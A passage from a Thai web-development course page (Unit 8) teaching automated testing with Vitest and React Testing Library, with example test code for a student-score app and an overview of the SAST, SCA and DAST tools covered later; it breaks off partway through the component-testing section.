<?php
$base_dir = "../";
$active_nav = "frontend";
?>
<!DOCTYPE html>
<html lang="th">

<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>หน่วยที่ 8: การทดสอบระบบ การแก้จุดบกพร่อง การวัดประสิทธิภาพ และการตรวจสอบความปลอดภัยซอฟต์แวร์</title>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Sarabun:wght@300;400;600;700&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="../assets/css/style.css?v=<?php echo filemtime(__DIR__ . "/../assets/css/style.css"); ?>">
    <style>
        .read-more { font-size: 0.9rem; color: #475569; background: #f0fdf4; border-left: 4px solid #04aa6d; padding: 8px 12px; border-radius: 6px; margin: 12px 0; }
        .read-more a { color: #047857; font-weight: 600; }
        .try-hint { font-size: 0.9rem; color: #1e3a8a; background: #eff6ff; border-left: 4px solid #2563eb; padding: 8px 12px; border-radius: 6px; margin: 12px 0; }
        .ethics-box { font-size: 0.95rem; color: #7f1d1d; background: #fef2f2; border-left: 4px solid #dc2626; padding: 10px 14px; border-radius: 6px; margin: 14px 0; }
    </style>
</head>

<body>

    <?php include '../components/navbar.php'; ?>

    <div class="page-header" style="background-color: var(--secondary); color: var(--white); padding: 40px 0;">
        <div class="container">
            <a href="index.php" class="back-link">
                <span class="arrow-icon">⬅</span>
                <span>กลับสู่หน้าหลักวิชา</span>
            </a>
            <h2>หน่วยที่ 8: การทดสอบระบบ การแก้จุดบกพร่อง การวัดประสิทธิภาพ และการตรวจสอบความปลอดภัยซอฟต์แวร์</h2>
            <p>สัปดาห์ที่ 12-13 | เวลาเรียนรวม 10 ชั่วโมง (ทฤษฎี 2 ชม. ปฏิบัติ 8 ชม.)</p>
        </div>
    </div>

    <div class="container">
        <div class="single-layout">

            <section class="lesson-section">
                <div class="key-concept-box">
                    <strong>🎯 สารสำคัญ (Key Concepts)</strong>
                    <p>
                        ระบบคะแนนที่สร้างมาตั้งแต่หน่วยที่ 5–7 "ใช้งานได้" แล้ว แต่ยังตอบไม่ได้ว่า <strong>ใช้งานได้ถูกต้องทุกกรณีหรือไม่ เร็วพอหรือไม่ และปลอดภัยหรือไม่</strong> การตอบด้วยการลองคลิกเองไม่พอ เพราะทำซ้ำไม่ได้และมองไม่เห็นปัญหาที่ซ่อนอยู่ หน่วยนี้จึงใช้เครื่องมือที่ทีมพัฒนาซอฟต์แวร์ใช้จริง แบ่งเป็น 3 กลุ่ม: (1) <strong>การทดสอบอัตโนมัติ (Automated Testing)</strong> ด้วย Vitest และ Testing Library (2) <strong>การแก้จุดบกพร่องและการวัดประสิทธิภาพ</strong> ด้วย DevTools, Lighthouse และ Core Web Vitals (3) <strong>การตรวจสอบคุณภาพและความปลอดภัย</strong> ด้วย <strong>SonarQube</strong> (อ่านซอร์สโค้ด: SAST), <strong>Trivy</strong> (ตรวจไลบรารีและ Docker Image: SCA) และ <strong>OWASP ZAP</strong> (ทดสอบเว็บที่รันอยู่จริง: DAST)
                    </p>
                    <p>
                        แต่ละเครื่องมือเห็นปัญหาคนละมุม ในปฏิบัติการจริงของหน่วยนี้ เทสต์จับ Mock ที่ตั้งค่าผิด, การวัด CLS พบเนื้อหากระโดดตอนโหลด, SonarQube พบ Promise ที่ไม่ได้จัดการ, Trivy พบช่องโหว่ระดับ HIGH 10 รายการใน Docker Image เก่า และ ZAP พบว่าเว็บไม่มี Security Header เลย ทุกปัญหาถูกแก้แล้ววัดซ้ำให้เห็นผล หลักสำคัญคือ <strong>"วัดก่อน แก้ แล้ววัดซ้ำ"</strong> และ <strong>"ไม่ใช่ทุกคำเตือนคือปัญหาจริง"</strong>: นักพัฒนาต้องอ่าน ตัดสินใจ และบันทึกเหตุผลได้
                    </p>
                </div>
            </section>

            <div class="link-course-box">
                🔗 <strong>เชื่อมโยงกับหน่วยที่ 7 และวิชา Back-End:</strong> หน่วยนี้ใช้โปรเจกต์ first-nextjs-app ที่ทำเสร็จใน
                <a href="unit7.php">หน่วยที่ 7: การพัฒนาเว็บแอปพลิเคชันแบบฟูลสแตกด้วย Next.js</a> และ Score API (Express + PostgreSQL 18) จากหน่วยที่ 6 การทดสอบฝั่ง API และการบันทึก Log เชื่อมโยงกับ
                <a href="<?php echo $base_dir; ?>backend/unit9.php">วิชา Back-End หน่วยที่ 9: Integration Testing &amp; Error Logging</a> และ Security Header ของ API เชื่อมโยงกับ
                <a href="<?php echo $base_dir; ?>backend/unit8.php">หน่วยที่ 8: User Authentication &amp; Security</a>
                เครื่องมือตรวจสอบทั้ง 3 ตัวรันผ่าน <strong>Docker</strong> จึงต้องมีพื้นที่ว่างประมาณ 7 GB สำหรับ Image (ZAP 3.5 GB, SonarQube 2.4 GB, Trivy 0.3 GB) และควรดาวน์โหลดล่วงหน้าก่อนคาบเรียน
            </div>

            <section class="lesson-section">
                <h3>🎯 จุดประสงค์การเรียนรู้ (Learning Objectives)</h3>
                <table class="grading-table" style="margin-top: 15px;">
                    <tr>
                        <th width="25%">โดเมนการเรียนรู้</th>
                        <th>รายละเอียดจุดประสงค์การเรียนรู้</th>
                    </tr>
                    <tr>
                        <td><strong>ด้านความรู้ (Knowledge - K)</strong></td>
                        <td>1. อธิบายระดับของการทดสอบ (Unit, Integration, E2E) และความแตกต่างของ SAST, SCA และ DAST ได้<br>2. อธิบายความหมายของ Core Web Vitals (LCP, INP, CLS) และเกณฑ์การประเมินได้<br>3. อธิบายหน้าที่ของ Security Headers, CSP, CVE และ Quality Gate และตีความผลจากเครื่องมือตรวจสอบได้</td>
                    </tr>
                    <tr>
                        <td><strong>ด้านทักษะ (Practice - P)</strong></td>
                        <td>1. เขียน Unit Test, Component Test และทดสอบ Route Handler ด้วย Vitest, Testing Library และ Mock พร้อมวัด Coverage ได้<br>2. ใช้ DevTools และ Lighthouse หาสาเหตุของปัญหาและวัดประสิทธิภาพก่อนและหลังแก้ไขได้<br>3. ติดตั้งและใช้งาน OWASP ZAP, Trivy และ SonarQube Community Edition ผ่าน Docker เพื่อสแกนเว็บ Next.js และ Score API ได้<br>4. แก้ไขปัญหาที่พบ (Security Headers, Dependency, Code Issue) และยืนยันผลด้วยการสแกนซ้ำได้</td>
                    </tr>
                    <tr>
                        <td><strong>ด้านเจตคติ (Attitude - A)</strong></td>
                        <td>1. ตระหนักถึงจริยธรรมและกฎหมาย: สแกนช่องโหว่เฉพาะระบบของตนเองหรือที่ได้รับอนุญาตเป็นลายลักษณ์อักษรเท่านั้น<br>2. ใช้หลักฐานจากการวัดผลในการตัดสินใจ และบันทึกเหตุผลเมื่อยอมรับความเสี่ยงหรือปิดคำเตือน</td>
                    </tr>
                </table>
            </section>

            <div class="key-concept-box">
                <strong>🗺️ สารบัญหน่วยที่ 8</strong>
                <ul style="margin: 10px 0 0 20px; line-height: 1.9;">
                    <li><a href="#topic-8-1">เรื่องที่ 8.1: ภาพรวมการทดสอบและการตรวจสอบคุณภาพ — ปิรามิดการทดสอบ, SAST, SCA และ DAST</a></li>
                    <li><a href="#topic-8-2">เรื่องที่ 8.2: Unit Test ด้วย Vitest — describe, it, expect และ Mock</a></li>
                    <li><a href="#topic-8-3">เรื่องที่ 8.3: Component Test และ Integration Test — Testing Library, vi.mock และ Coverage</a></li>
                    <li><a href="#topic-8-4">เรื่องที่ 8.4: การแก้จุดบกพร่อง (Debugging) — DevTools, Log ฝั่งเซิร์ฟเวอร์ และ Breakpoint</a></li>
                    <li><a href="#topic-8-5">เรื่องที่ 8.5: การวัดประสิทธิภาพ — Core Web Vitals และ Lighthouse</a></li>
                    <li><a href="#topic-8-6">เรื่องที่ 8.6: Security Headers และ Content Security Policy (CSP)</a></li>
                    <li><a href="#topic-8-7">เรื่องที่ 8.7: การติดตั้งและใช้งาน OWASP ZAP (Zed Attack Proxy)</a></li>
                    <li><a href="#topic-8-8">เรื่องที่ 8.8: การติดตั้งและใช้งาน Trivy (Vulnerability Scanner)</a></li>
                    <li><a href="#topic-8-9">เรื่องที่ 8.9: การติดตั้งและใช้งาน SonarQube Community Edition และ Quality Pipeline</a></li>
                    <li><a href="#workshop">ปฏิบัติการ: ทดสอบ วัดผล และตรวจความปลอดภัยของระบบคะแนนแบบครบวงจร (9 ขั้นตอน)</a></li>
                </ul>
            </div>

            <div class="key-concept-box" style="border-left-color:#2563eb;">
                <strong>▶ วิธีใช้บทเรียนนี้</strong>
                <p>กล่องโค้ด <strong>TypeScript</strong> และ <strong>TSX (React)</strong> มีปุ่ม <strong style="color:#2563eb;">▶ ตรวจ Type แล้วรัน</strong> และ <strong style="color:#7c3aed;">⚡ รันแบบ tsx</strong> เหมือนหน่วยที่ 4–7 กล่องที่ต่อ Score API จำลองที่ <code class="inline-code">http://localhost:4000</code> จะแสดงคำขอเป็นบรรทัด 🌐 สีฟ้า</p>
                <ul style="margin: 8px 0 8px 20px; line-height: 1.8;">
                    <li>Vitest, ZAP, Trivy และ SonarQube ทำงานในหน้าเว็บนี้ไม่ได้ ตัวอย่างในส่วนทฤษฎีจึง <strong>เขียนกลไกแบบย่อ</strong> ให้เห็นหลักการ เช่น ตัวรันเทสต์ขนาดเล็ก ตัวตรวจ Header แบบเดียวกับกฎของ ZAP และตัวเทียบเวอร์ชันแบบเดียวกับ Trivy แล้วใช้เครื่องมือจริงในปฏิบัติการ</li>
                    <li>กล่องที่เขียนว่า <strong>Output</strong> คือผลลัพธ์จากการรันจริงทั้งหมด: Vitest 5.1, OWASP ZAP 2.17.1, Trivy 0.77.0, SonarQube Community Build 26.12 และ SonarScanner CLI 8.5 บน Docker</li>
                </ul>
                <p><strong>คลิกแก้ไขโค้ดได้เลย</strong> บรรทัดที่ขึ้นต้นด้วย <code class="inline-code">// ❌</code> ให้ลบ <code class="inline-code">//</code> ออกแล้วกดตรวจ Type ถ้าแก้จนสับสนให้กด <strong>↺ คืนค่าเดิม</strong></p>
            </div>

            <hr style="margin: 40px 0; border: 0; border-top: 1px dashed #cbd5e1;">

            <section class="lesson-section">
                <h3>📘 3. เนื้อหาทางทฤษฎีเชิงลึก (Theoretical Core)</h3>

                <!-- ===================== 8.1 ===================== -->
                <h4 class="topic-title" id="topic-8-1">เรื่องที่ 8.1: ภาพรวมการทดสอบและการตรวจสอบคุณภาพ — ปิรามิดการทดสอบ, SAST, SCA และ DAST</h4>
                <p>
                    <strong>การทดสอบซอฟต์แวร์ (Software Testing)</strong> คือการตรวจว่าโปรแกรมทำงานตรงกับที่คาดหวัง ส่วน <strong>การทดสอบอัตโนมัติ</strong> คือการเขียนโค้ดอีกชุดหนึ่งให้ตรวจแทนเรา ข้อดีคือรันซ้ำได้ทุกครั้งที่แก้โค้ดในไม่กี่วินาที จึงจับ <strong>Regression</strong> (ของที่เคยทำงาน กลับพังเพราะแก้ส่วนอื่น) ได้ก่อนผู้ใช้เจอ การทดสอบการทำงานแบ่งเป็น 3 ระดับตาม <strong>ปิรามิดการทดสอบ (Test Pyramid)</strong> ด้านซ้ายของรูปที่ 8.1: ฐานกว้างคือ Unit Test ที่เร็วและเขียนได้มาก ยอดแคบคือ E2E Test ที่เปิดเบราว์เซอร์จริงแต่ช้าและเปราะบาง
                </p>
                <div class="image-container">
                    <div>
                        <figure class="custom-image-box" style="max-width: 860px;">
                            <img src="img/unit8-testing-map.svg" alt="แผนภาพซ้ายเป็นปิรามิดการทดสอบ ฐานคือ Unit Test เร็วและจำนวนมาก กลางคือ Integration Test ยอดคือ E2E Test ช้าและจำนวนน้อย ด้านขวาเป็นการตรวจ 3 แบบ คือ SAST ใช้ SonarQube อ่านซอร์สโค้ด, SCA ใช้ Trivy ตรวจไลบรารีและ Image, DAST ใช้ OWASP ZAP ยิงคำขอเข้าเว็บที่รันจริง ด้านล่างเป็นปัญหาจริงที่แต่ละเครื่องมือพบในปฏิบัติการ" class="responsive-img">
                            <figcaption class="image-caption">
                                <strong>รูปที่ 8.1:</strong> ปิรามิดการทดสอบ และการตรวจคุณภาพและความปลอดภัย 3 แบบ พร้อมตัวอย่างปัญหาจริงที่พบในปฏิบัติการ
                                <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพประกอบจัดทำขึ้นสำหรับบทเรียนนี้</span>
                            </figcaption>
                        </figure>
                    </div>
                </div>
                <p>
                    เทสต์ตรวจได้เฉพาะสิ่งที่เราคิดจะตรวจ จึงต้องมีการตรวจอีก 3 แบบด้านขวาของรูปที่ 8.1 ซึ่งมาจากศัพท์ด้านความปลอดภัย: <strong>SAST (Static Application Security Testing)</strong> อ่านซอร์สโค้ดโดยไม่ต้องรัน หาบั๊กและโค้ดที่ดูแลยาก, <strong>SCA (Software Composition Analysis)</strong> ตรวจว่าไลบรารีและระบบปฏิบัติการใน Docker Image ที่เรานำมาใช้มีช่องโหว่ที่ประกาศแล้วหรือไม่ (เว็บ Next.js หนึ่งโปรเจกต์มีแพ็กเกจใน node_modules หลายร้อยตัวที่เราไม่ได้เขียนเอง) และ <strong>DAST (Dynamic Application Security Testing)</strong> ส่งคำขอเข้าเว็บที่รันอยู่จริงแล้ววิเคราะห์คำตอบ เหมือนผู้โจมตีมองจากภายนอก
                </p>
                <p>
                    หัวใจของการทดสอบอัตโนมัติคือรูปแบบ <strong>AAA: Arrange (เตรียมข้อมูล) → Act (เรียกสิ่งที่ทดสอบ) → Assert (ตรวจผลด้วย expect)</strong> ตัวอย่างต่อไปนี้เขียนตัวรันเทสต์ขนาดเล็กเองด้วยฟังก์ชัน <code class="inline-code">it</code> และ <code class="inline-code">expect</code> เพื่อให้เห็นว่า Vitest ทำงานอย่างไรภายใน แล้วทดสอบ <code class="inline-code">getGrade</code> เวอร์ชันที่มีบั๊กแฝงอยู่:
                </p>
<div class="code-window" data-run-ts>
    <div class="code-header">
        <span class="code-lang">TypeScript</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>// ตัวรันเทสต์ขนาดเล็ก: หลักการเดียวกับ Vitest (it = กรณีทดสอบ, expect = ตรวจผล)
const results: { name: string; error?: string }[] = [];

function it(name: string, fn: () =&gt; void) {
  try {
    fn();
    results.push({ name });
  } catch (err) {
    results.push({ name, error: (err as Error).message });
  }
}

function expect&lt;T&gt;(actual: T) {
  return {
    toBe(expected: T) {
      if (actual !== expected) throw new Error(`expected ${JSON.stringify(expected)}, received ${JSON.stringify(actual)}`);
    },
  };
}

// โค้ดที่ทดสอบ: ตัดเกรดตามตารางของหน่วยที่ 4 (มีบั๊กแฝงอยู่ 1 จุด)
const table = [
  { min: 80, grade: "4" },
  { min: 75, grade: "3.5" },
  { min: 50, grade: "1" },
  { min: 0, grade: "0" },
];
function getGrade(score: number): string {
  return table.find((row) =&gt; score &gt; row.min)?.grade ?? "0";
}

// Arrange → Act → Assert: เน้นค่าที่ขอบของแต่ละช่วง (Boundary Value) เพราะบั๊กชอบซ่อนตรงนั้น
it("คะแนน 95 ได้เกรด 4", () =&gt; expect(getGrade(95)).toBe("4"));
it("คะแนน 80 ได้เกรด 4 (ขอบล่างพอดี)", () =&gt; expect(getGrade(80)).toBe("4"));
it("คะแนน 79 ได้เกรด 3.5", () =&gt; expect(getGrade(79)).toBe("3.5"));
it("คะแนน 50 ได้เกรด 1 (ผ่านพอดี)", () =&gt; expect(getGrade(50)).toBe("1"));
it("คะแนน 49 ได้เกรด 0", () =&gt; expect(getGrade(49)).toBe("0"));

for (const r of results) console.log(r.error ? `× ${r.name}\n    → ${r.error}` : `✓ ${r.name}`);
const failed = results.filter((r) =&gt; r.error).length;
console.log(`\nTests  ${failed ? failed + " failed | " : ""}${results.length - failed} passed (${results.length})`);</pre>
</div>
                <div class="try-hint">🔍 <strong>ลองทำ:</strong> (1) รันแล้วดูว่าเทสต์ข้อใดล้ม ข้อความ <code class="inline-code">expected "4", received "3.5"</code> บอกตำแหน่งบั๊กได้ทันที (2) แก้ <code class="inline-code">score &gt; row.min</code> เป็น <code class="inline-code">score &gt;= row.min</code> แล้วรันใหม่จนผ่านทั้งหมด (3) สังเกตว่าถ้าทดสอบเฉพาะคะแนน 95 และ 49 จะไม่มีวันเจอบั๊กนี้ เทสต์ที่ดีต้องครอบคลุมค่าขอบ</div>
                <p class="read-more">📚 อ่านเพิ่มเติม: <a href="https://nextjs.org/docs/app/guides/testing" target="_blank" rel="noopener">Next.js — Testing</a> · <a href="https://owasp.org/www-project-devsecops-guideline/" target="_blank" rel="noopener">OWASP DevSecOps Guideline</a> · <a href="https://developer.mozilla.org/en-US/docs/Learn_web_development/Extensions/Testing" target="_blank" rel="noopener">MDN — Cross-browser testing</a></p>

                <!-- ===================== 8.2 ===================== -->
                <h4 class="topic-title" id="topic-8-2">เรื่องที่ 8.2: Unit Test ด้วย Vitest — describe, it, expect และ Mock</h4>
                <p>
                    <strong>Vitest</strong> เป็นตัวรันเทสต์ที่สร้างบน Vite จึงเข้าใจ TypeScript และ JSX ได้ทันทีโดยไม่ต้องตั้งค่ามาก เอกสารของ Next.js แนะนำคู่กับ <strong>React Testing Library</strong> ไฟล์เทสต์ตั้งชื่อลงท้ายด้วย <code class="inline-code">.test.ts</code> หรือ <code class="inline-code">.test.tsx</code> คำสั่งที่ใช้บ่อย:
                </p>
                <table class="grading-table" style="margin: 15px 0;">
                    <tr><th width="30%">คำสั่ง / ฟังก์ชัน</th><th>ความหมาย</th></tr>
                    <tr><td><code>describe("ชื่อกลุ่ม", fn)</code></td><td>จัดกลุ่มเทสต์ของสิ่งเดียวกัน ทำให้รายงานอ่านง่าย</td></tr>
                    <tr><td><code>it("พฤติกรรมที่คาดหวัง", fn)</code></td><td>หนึ่งกรณีทดสอบ (ใช้ <code>test</code> แทนได้) ตั้งชื่อเป็นประโยคที่บอกพฤติกรรม</td></tr>
                    <tr><td><code>it.each([...])("... %s", fn)</code></td><td>รันเทสต์เดิมกับข้อมูลหลายชุด ได้รายงานแยกทีละชุด</td></tr>
                    <tr><td><code>expect(x).toBe(y)</code></td><td>เทียบด้วย <code>===</code> ใช้กับค่าพื้นฐาน (ตัวเลข ข้อความ boolean)</td></tr>
                    <tr><td><code>expect(x).toEqual(y)</code></td><td>เทียบเนื้อหาของออบเจกต์และอาร์เรย์ทุกชั้น (Deep Equality)</td></tr>
                    <tr><td><code>toMatchObject</code>, <code>toHaveLength</code>, <code>toContain</code>, <code>toThrow</code></td><td>ตรวจบางส่วนของออบเจกต์ ความยาว สมาชิก และการโยน Error</td></tr>
                    <tr><td><code>vi.fn()</code></td><td>ฟังก์ชันจำลอง (Mock) ที่จดทุกครั้งที่ถูกเรียก ตรวจด้วย <code>toHaveBeenCalledWith(...)</code></td></tr>
                    <tr><td><code>beforeEach(fn)</code>, <code>afterEach(fn)</code></td><td>โค้ดที่รันก่อนและหลังทุกเทสต์ เช่น ล้างค่า Mock หรือล้าง DOM</td></tr>
                </table>
                <p>
                    <strong>Mock</strong> คือของปลอมที่ใช้แทนส่วนที่ไม่ต้องการให้ทำงานจริงในเทสต์ เช่น API ฐานข้อมูล หรือฟังก์ชันที่ส่งมาทาง Props ทำให้เทสต์เร็ว ผลแน่นอน และทดสอบกรณีที่ทำให้เกิดขึ้นจริงได้ยาก เช่น API ล่ม ตัวอย่างนี้เขียน <code class="inline-code">vi.fn()</code> แบบย่อขึ้นเอง แล้วใช้ทดสอบฟังก์ชันที่รับ Callback:
                </p>
<div class="code-window" data-run-ts>
    <div class="code-header">
        <span class="code-lang">TypeScript</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>// vi.fn() แบบย่อ: ฟังก์ชันที่จดอาร์กิวเมนต์ของทุกครั้งที่ถูกเรียก และกำหนดค่าที่คืนได้
function fn&lt;A extends unknown[], R&gt;(impl: (...args: A) =&gt; R) {
  const calls: A[] = [];
  const mock = (...args: A): R =&gt; {
    calls.push(args);
    return impl(...args);
  };
  return Object.assign(mock, { calls });
}

// โค้ดที่ทดสอบ: ตรวจข้อมูลจากฟอร์มก่อนส่งให้ onAdd (คล้าย AddStudentForm)
async function submit(name: string, scoreText: string, onAdd: (name: string, score: number) =&gt; Promise&lt;boolean&gt;) {
  const score = Number(scoreText);
  if (name.trim() === "" || scoreText.trim() === "" || !Number.isInteger(score)) return "ข้อมูลไม่ครบ";
  return (await onAdd(name.trim(), score)) ? "บันทึกแล้ว" : "บันทึกไม่สำเร็จ";
}

// กรณีที่ 1: API ตอบสำเร็จ
const onAddOk = fn(async (_name: string, _score: number) =&gt; true);
console.log("ผลลัพธ์:", await submit("  ชูใจ เรียนดี ", "88", onAddOk));
console.log("ถูกเรียก", onAddOk.calls.length, "ครั้ง ด้วย", JSON.stringify(onAddOk.calls[0]));

// กรณีที่ 2: API ล้มเหลว (ทำให้เกิดขึ้นจริงได้ยาก แต่ Mock ทำได้ทันที)
const onAddFail = fn(async (_name: string, _score: number) =&gt; false);
console.log("ผลลัพธ์:", await submit("มานะ", "70", onAddFail));

// กรณีที่ 3: ข้อมูลไม่ครบ ต้องไม่เรียก API เลย
const onAddNever = fn(async (_name: string, _score: number) =&gt; true);
console.log("ผลลัพธ์:", await submit("มานะ", "", onAddNever), "| ถูกเรียก", onAddNever.calls.length, "ครั้ง");

// toBe กับ toEqual: ออบเจกต์ 2 ก้อนที่หน้าตาเหมือนกันไม่ใช่ตัวเดียวกัน
const a = { name: "ชูใจ", score: 88 };
const b = { name: "ชูใจ", score: 88 };
console.log("a === b (toBe):", a === b, "| เนื้อหาเหมือนกัน (toEqual):", JSON.stringify(a) === JSON.stringify(b));
// ❌ onAddOk("ชูใจ", "88");</pre>
</div>
                <div class="try-hint">🔍 <strong>ลองทำ:</strong> (1) สังเกตว่ากรณีที่ 3 ฟังก์ชันจำลองถูกเรียก 0 ครั้ง ซึ่งเป็นสิ่งที่เทสต์จริงตรวจด้วย <code class="inline-code">expect(onAdd).not.toHaveBeenCalled()</code> (2) ลบ <code class="inline-code">//</code> หน้าบรรทัด ❌ แล้วกดตรวจ Type จะพบ <code class="inline-code">Argument of type 'string' is not assignable to parameter of type 'number'.</code> เพราะ Mock มี Type เดียวกับของจริง (3) ส่ง <code class="inline-code">"7.5"</code> เป็นคะแนนแล้วดูผล</div>
                <p>เทสต์จริงของ <code class="inline-code">parseStudentInput</code> (จากหน่วยที่ 7) ในปฏิบัติการใช้ <code class="inline-code">it.each</code> ทดสอบคะแนนที่ไม่ถูกต้อง 5 แบบในบรรทัดเดียว และทดสอบค่าขอบ 0 กับ 100:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">tests/unit/validation.test.ts</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>import { describe, expect, it } from "vitest";
import { parseStudentInput } from "@/lib/validation";

describe("parseStudentInput", () =&gt; {
  it("รับข้อมูลที่ถูกต้อง และตัดช่องว่างหัวท้าย", () =&gt; {
    expect(parseStudentInput("  ชูใจ เรียนดี ", " 88 ")).toEqual({
      ok: true,
      value: { name: "ชูใจ เรียนดี", score: 88 },
    });
  });

  it("แจ้ง Error เมื่อชื่อว่าง", () =&gt; {
    const result = parseStudentInput("   ", "70");
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.errors.name).toBe("กรุณากรอกชื่อ");
  });

  // it.each รันเทสต์เดียวกันกับข้อมูลหลายชุด ได้รายงานแยกทีละกรณี
  it.each(["", "150", "-1", "7.5", "abc"])("ปฏิเสธคะแนน %j", (score) =&gt; {
    const result = parseStudentInput("มานะ", score);
    expect(result).toEqual({ ok: false, errors: { score: "คะแนนต้องเป็นจำนวนเต็ม 0–100" } });
  });

  it("รับคะแนนขอบเขต 0 และ 100", () =&gt; {
    expect(parseStudentInput("ก", "0").ok).toBe(true);
    expect(parseStudentInput("ก", "100").ok).toBe(true);
  });

  it("ปฏิเสธชื่อที่ยาวเกิน 100 ตัวอักษร", () =&gt; {
    const result = parseStudentInput("ก".repeat(101), "50");
    expect(result).toMatchObject({ ok: false, errors: { name: "ชื่อยาวได้ไม่เกิน 100 ตัวอักษร" } });
  });
});</pre>
</div>
                <p class="read-more">📚 อ่านเพิ่มเติม: <a href="https://nextjs.org/docs/app/guides/testing/vitest" target="_blank" rel="noopener">Next.js — How to set up Vitest</a> · <a href="https://vitest.dev/api/expect.html" target="_blank" rel="noopener">Vitest — expect</a> · <a href="https://vitest.dev/guide/mocking.html" target="_blank" rel="noopener">Vitest — Mocking</a></p>

                <!-- ===================== 8.3 ===================== -->
                <h4 class="topic-title" id="topic-8-3">เรื่องที่ 8.3: Component Test และ Integration Test — Testing Library, vi.mock และ Coverage</h4>
                <p>
                    <strong>React Testing Library</strong> ทดสอบคอมโพเนนต์ <strong>แบบที่ผู้ใช้มองเห็น</strong> ไม่ใช่ตรวจ State ภายใน: <code class="inline-code">render()</code> วาดคอมโพเนนต์ลงใน DOM จำลอง (jsdom), <code class="inline-code">screen</code> ค้นหาองค์ประกอบ และ <code class="inline-code">userEvent</code> จำลองการพิมพ์และคลิกเหมือนผู้ใช้จริง ลำดับการค้นหาที่แนะนำคือ <code class="inline-code">getByRole</code> (ปุ่ม ลิงก์ หัวข้อ) → <code class="inline-code">getByLabelText</code> (ช่องกรอกที่มีป้ายกำกับ) → <code class="inline-code">getByText</code> เพราะเป็นสิ่งเดียวกับที่โปรแกรมอ่านหน้าจอใช้ ถ้าเทสต์หาปุ่มด้วย Role ไม่เจอ แปลว่าผู้พิการทางสายตาก็หาไม่เจอเช่นกัน การทดสอบจึงช่วยเรื่อง <strong>Accessibility</strong> ไปพร้อมกัน ตัวอย่างจากปฏิบัติการ ทดสอบฟอร์มเพิ่มนักศึกษาของหน่วยที่ 5:
                </p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">tests/components/AddStudentForm.test.tsx</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>import { afterEach, describe, expect, it, vi } from "vitest";
import { cleanup, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import AddStudentForm from "@/app/components/students/AddStudentForm";

afterEach(cleanup); // ล้าง DOM ระหว่างเทสต์

describe("AddStudentForm", () =&gt; {
  it("ส่งชื่อที่ตัดช่องว่างแล้วและคะแนนเป็นตัวเลข แล้วล้างฟอร์มเมื่อสำเร็จ", async () =&gt; {
    const user = userEvent.setup();
    const onAdd = vi.fn().mockResolvedValue(true); // ฟังก์ชันจำลอง (Mock) ที่บันทึกการเรียก
    render(&lt;AddStudentForm onAdd={onAdd} /&gt;);

    // ค้นหาแบบเดียวกับที่ผู้ใช้มองเห็น: ใช้ป้ายกำกับ (aria-label) และข้อความบนปุ่ม
    await user.type(screen.getByLabelText("ชื่อ-นามสกุล"), "  ชูใจ เรียนดี ");
    await user.type(screen.getByLabelText("คะแนน"), "88");
    await user.click(screen.getByRole("button", { name: "+ เพิ่มนักศึกษา" }));

    expect(onAdd).toHaveBeenCalledWith("ชูใจ เรียนดี", 88);
    expect(screen.getByLabelText("ชื่อ-นามสกุล")).toHaveProperty("value", "");
  });

  it("ปิดปุ่มระหว่างรอ และคงค่าที่กรอกไว้เมื่อบันทึกไม่สำเร็จ", async () =&gt; {
    const user = userEvent.setup();
    let finish: (ok: boolean) =&gt; void = () =&gt; {};
    const onAdd = vi.fn(() =&gt; new Promise&lt;boolean&gt;((resolve) =&gt; (finish = resolve)));
    render(&lt;AddStudentForm onAdd={onAdd} /&gt;);

    await user.type(screen.getByLabelText("ชื่อ-นามสกุล"), "มานะ");
    await user.click(screen.getByRole("button", { name: "+ เพิ่มนักศึกษา" }));
    expect(screen.getByRole("button", { name: "กำลังบันทึก..." })).toHaveProperty("disabled", true);

    finish(false); // API ตอบว่าไม่สำเร็จ
    expect(await screen.findByRole("button", { name: "+ เพิ่มนักศึกษา" })).toHaveProperty("disabled", false);
    expect(screen.getByLabelText("ชื่อ-นามสกุล")).toHaveProperty("value", "มานะ");
    expect(onAdd).toHaveBeenCalledWith("มานะ", Number.NaN); // ช่องคะแนนว่างส่ง NaN ให้ฝั่งตรวจสอบ
  });
});</pre>
</div>
                <p>
